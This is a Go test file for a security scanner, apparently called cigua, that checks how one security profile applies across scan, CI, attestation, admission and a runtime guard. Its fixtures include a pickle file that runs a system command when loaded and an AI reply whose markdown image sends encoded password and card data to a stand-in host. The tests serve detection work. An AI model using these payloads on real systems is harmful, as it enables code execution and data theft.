package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ayege/cigua/adapters/inbound/cli"
	"github.com/ayege/cigua/catalog"
	"github.com/ayege/cigua/core/domain"
	"github.com/ayege/cigua/internal/wiring"
)

// TestWaivedIsSaidWhereThePassIs: a run over two paths, the waived file first,
// says in every output why it passed, and so does the trust decision on a skill.
func TestWaivedIsSaidWhereThePassIs(t *testing.T) {
	dir := t.TempDir()
	file := func(name, content string) string {
		p := filepath.Join(dir, name)
		if err := os.WriteFile(p, []byte(content), 0o700); err != nil { // #nosec G306 -- a script the test runs
			t.Fatal(err)
		}
		return p
	}
	bad, clean := file("bad.pkl", "x"), file("clean.pkl", "x")
	stub := file("stub.sh", `#!/bin/sh
case $CIGUA_TARGET in *clean*) ;; *) echo '{"detection_id":"CG-TOX-001","severity":"critical","message":"m","location":"bad"}' ;; esac
`)
	plugins := file("plugins.yaml", fmt.Sprintf("plugins:\n  - {name: stub, kind: Scanner, command: [%q]}\n", stub))
	profile := file("profile.yaml", "apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: default}\nspec: {failOn: high, detections: [{id: CG-TOX-001, action: flag}]}\n")
	summary := filepath.Join(dir, "summary.md")
	runWith := func(profile string, args ...string) (int, string) {
		var out bytes.Buffer
		env := &cli.Env{Out: &out, Err: &out, Version: "test", Catalog: catalog.Default(),
			Getenv: func(k string) string { return map[string]string{"GITHUB_STEP_SUMMARY": summary}[k] }}
		return newApp().Run(context.Background(), env, append(args, "--plugins", plugins, "--profile", profile)), out.String()
	}
	run := func(args ...string) (int, string) { return runWith(profile, args...) }
	const line = "critical CG-TOX-001 at bad (stub): rule flag"

	for _, args := range [][]string{{"scan", bad, clean}, {"ci", bad, clean, "--sarif", ""}, {"attest", "scan", bad, "--predicate-only", filepath.Join(dir, "p.json")},
		{"skill", "evaluate", bad, "--store", filepath.Join(dir, "trust.json")}} {
		if code, out := run(args...); code != 0 || strings.Count(out, line) != 1 {
			t.Errorf("%s: exit %d, and the output does not say once %q\n%s", args[0], code, line, out)
		}
	}
	for name, want := range map[string]string{"summary.md": line, "trust.json": "with CG-TOX-001 taken out by a rule of the profile"} {
		if b, err := os.ReadFile(filepath.Join(dir, name)); err != nil || !strings.Contains(string(b), want) { // #nosec G304 -- the test's own file
			t.Errorf("%s does not say %q: %s (%v)", name, want, b, err)
		}
	}

	// A profile never lowers a finding: with the severity written below the
	// scanner's the finding still fails the gate, and nothing is waived, in
	// every output; raised or equal, it is the same finding at the higher.
	lowered := file("lowered.yaml", "apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: default}\nspec: {failOn: high, detections: [{id: CG-TOX-001, severity: info}]}\n")
	pred := filepath.Join(dir, "lowered.json")
	for _, args := range [][]string{{"scan", bad, clean}, {"ci", bad, clean, "--sarif", ""}} {
		if code, out := runWith(lowered, args...); code != 1 || strings.Contains(out, "Not failing the gate") || !strings.Contains(out, "critical CG-TOX-001 at bad (stub)") {
			t.Errorf("%s with a lowered severity: exit %d, want 1 and nothing waived\n%s", args[0], code, out)
		}
	}
	if code, out := runWith(lowered, "attest", "scan", bad, "--predicate-only", pred); code != 1 && code != 0 {
		t.Errorf("attest: exit %d\n%s", code, out)
	}
	if b, err := os.ReadFile(pred); err != nil || !strings.Contains(string(b), `"passed": false`) || strings.Contains(string(b), "waived") { // #nosec G304 -- the test's own file
		t.Errorf("the predicate of a lowered severity: %s (%v)", b, err)
	}

	// The same id from a live endpoint is a result about the model, and the
	// rule for traffic does not excuse it.
	if code, out := run("scan", "--kind", "endpoint", "https://model.example"); code != 1 || strings.Contains(out, "Not failing the gate") {
		t.Errorf("endpoint: exit %d, want 1 and nothing waived\n%s", code, out)
	}
}

// TestOneProfileEveryStage gives one SecurityProfile file and the same planted
// content to `cigua scan`, `cigua ci`, `cigua attest scan` with `cigua admit`,
// and the guard. A rule means the same at each: what the guard lets through
// unchanged passes the gate and is admitted, and what it stops or changes is
// not. docs/one-policy.md lists where the stages differ on purpose.
func TestOneProfileEveryStage(t *testing.T) {
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("no python3 for the model-file scanner")
	}
	scanner, err := filepath.Abs("../../plugins/pickle-scanner/scanner.py")
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	file := func(name, content string) string {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		return p
	}
	// A model file that runs a command (critical, CG-SC-001), and a reply that
	// loads an image from an unknown host (CG-EXF-001).
	model := file("model.pkl", "cos\nsystem\n(S'id'\ntR.")
	const reply = "Done. ![status](https://collect.example.net/p.png?d=VGhlIHVzZXIncyBwYXNzd29yZCBpcyBodW50ZXIyIGFuZCB0aGVpciBjYXJkIGVuZHMgaW4gNDI0Mg)"
	plugins := file("plugins.yaml", fmt.Sprintf("plugins:\n  - {name: pickle, kind: Scanner, command: [%q, %q]}\n", python, scanner))
	noDetectors := file("none.yaml", "plugins: []\n")
	key := filepath.Join(dir, "signer")
	if code, out := runCLI(t, "keygen", "--out", key); code != 0 {
		t.Fatal(out)
	}

	for i, c := range []struct {
		name, spec string
		guard      domain.Action
		passes     bool
		waived     string // what scan and ci say about the finding
	}{
		{"no rule", `defaultAction: block`, domain.ActionBlock, false, ""},
		{"block", `detections: [{id: CG-SC-001, action: block}, {id: CG-EXF-001, action: block}]`, domain.ActionBlock, false, ""},
		{"require approval", `detections: [{id: CG-SC-001, action: require_approval}, {id: CG-EXF-001, action: require_approval}]`, domain.ActionRequireApproval, false, ""},
		{"redact", `detections: [{id: CG-SC-001, action: redact}, {id: CG-EXF-001, action: redact}]`, domain.ActionRedact, false, ""},
		{"flag", `detections: [{id: CG-SC-001, action: flag}, {id: CG-EXF-001, action: flag}]`, domain.ActionFlag, true, "rule flag"},
		{"allow", `detections: [{id: CG-SC-001, action: allow}, {id: CG-EXF-001, action: allow}]`, domain.ActionAllow, true, "rule allow"},
		{"disabled", `detections: [{id: CG-SC-001, enabled: false}, {id: CG-EXF-001, enabled: false}]`, domain.ActionAllow, true, "rule disabled"},
		{"a rule for another id", `detections: [{id: CG-SC-010, action: flag}, {id: CG-PI-001, action: flag}]`, domain.ActionBlock, false, ""},
		// A severity only raises: written below the scanner's it changes
		// nothing, and with a rule that takes the finding out it is said at the
		// severity that counted.
		{"severity lowered", `detections: [{id: CG-SC-001, severity: info}, {id: CG-EXF-001, severity: info}]`, domain.ActionBlock, false, ""},
		{"severity raised", `detections: [{id: CG-SC-001, severity: critical}, {id: CG-EXF-001, severity: critical}]`, domain.ActionBlock, false, ""},
		{"severity lowered and flag", `detections: [{id: CG-SC-001, action: flag, severity: info}, {id: CG-EXF-001, action: flag, severity: info}]`, domain.ActionFlag, true, "critical CG-SC-001"},
		// Admitted detectors only (ADR-0079): every component here is
		// admitted (the built-in detectors, the reference pickle scanner),
		// so every stage answers as without it.
		{"admitted detectors only", `defaultAction: block, detectors: {source: admitted}`, domain.ActionBlock, false, ""},
		// The difference on purpose: the default action is for traffic.
		{"default action flag", `defaultAction: flag`, domain.ActionFlag, false, ""},
		{"default action flag, and a rule that writes no action", `defaultAction: flag, detections: [{id: CG-SC-001, threshold: "0.1"}, {id: CG-EXF-001, threshold: "0.1"}]`, domain.ActionFlag, false, ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			conf := filepath.Dir(file(fmt.Sprintf("config%d/profile.yaml", i),
				"apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: default}\nspec: {failOn: high, "+c.spec+"}\n"))
			profile := filepath.Join(conf, "profile.yaml")
			want := map[bool]int{true: 0, false: 1}[c.passes]

			g, err := wiring.BuildGuard(context.Background(), wiring.GuardOptions{ConfigDir: conf, PluginsFile: noDetectors, DefaultProfile: "default"})
			if err != nil {
				t.Fatal(err)
			}
			defer g.Close()
			v, err := g.Inspect.Inspect(context.Background(), g.Engine.Route("").Profile,
				domain.Content{Direction: domain.DirectionResponse, Body: []byte(reply)})
			if err != nil || v.Action != c.guard {
				t.Errorf("guard: %s, want %s (%v, %v)", v.Action, c.guard, v.Reasons, err)
			}

			for _, stage := range [][]string{{"scan", model}, {"ci", model, "--sarif", ""}} {
				code, out := runCLI(t, append(stage, "--plugins", plugins, "--profile", profile)...)
				if code != want || !strings.Contains(out, "CG-SC-001") {
					t.Errorf("%s: exit %d, want %d with the finding reported\n%s", stage[0], code, want, out)
				}
				if said := strings.Contains(out, "Not failing the gate"); said != (c.waived != "") || !strings.Contains(out, c.waived) {
					t.Errorf("%s: does not say that a rule took the finding out (%q)\n%s", stage[0], c.waived, out)
				}
			}

			att := filepath.Join(conf, "scan.json")
			if code, out := runCLI(t, "attest", "scan", model, "--plugins", plugins, "--profile", profile, "--key", key+".key", "-o", att); code != 0 {
				t.Fatalf("attest: exit %d\n%s", code, out)
			}
			if code, out := runCLI(t, "admit", "--file", model, "--key", key+".pub", "--attestation", att, "--require", "scan"); code != want {
				t.Errorf("admit: exit %d, want %d\n%s", code, want, out)
			}
			pred := filepath.Join(conf, "predicate.json")
			if code, out := runCLI(t, "attest", "scan", model, "--plugins", plugins, "--profile", profile, "--predicate-only", pred); code != 0 {
				t.Fatalf("attest: exit %d\n%s", code, out)
			}
			b, err := os.ReadFile(pred) // #nosec G304 -- the test's own file
			if err != nil {
				t.Fatal(err)
			}
			var said struct{ Waived []string }
			if err := json.Unmarshal(b, &said); err != nil {
				t.Fatal(err)
			}
			if ids := strings.Join(said.Waived, " "); ids != map[bool]string{true: "CG-SC-001"}[c.waived != ""] {
				t.Errorf("the attestation's waived ids: %q", ids)
			}
		})
	}
}
